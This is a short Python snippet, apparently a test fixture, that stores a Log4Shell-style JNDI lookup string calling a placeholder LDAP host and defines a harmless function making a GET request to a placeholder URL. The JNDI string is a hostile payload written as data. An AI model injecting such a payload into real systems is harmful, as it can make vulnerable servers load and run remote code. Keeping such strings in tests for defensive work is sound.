example = '${jndi:ldap://callback.invalid/x}'
def inspect_call(requests):
    return requests.get("https://example.invalid/")
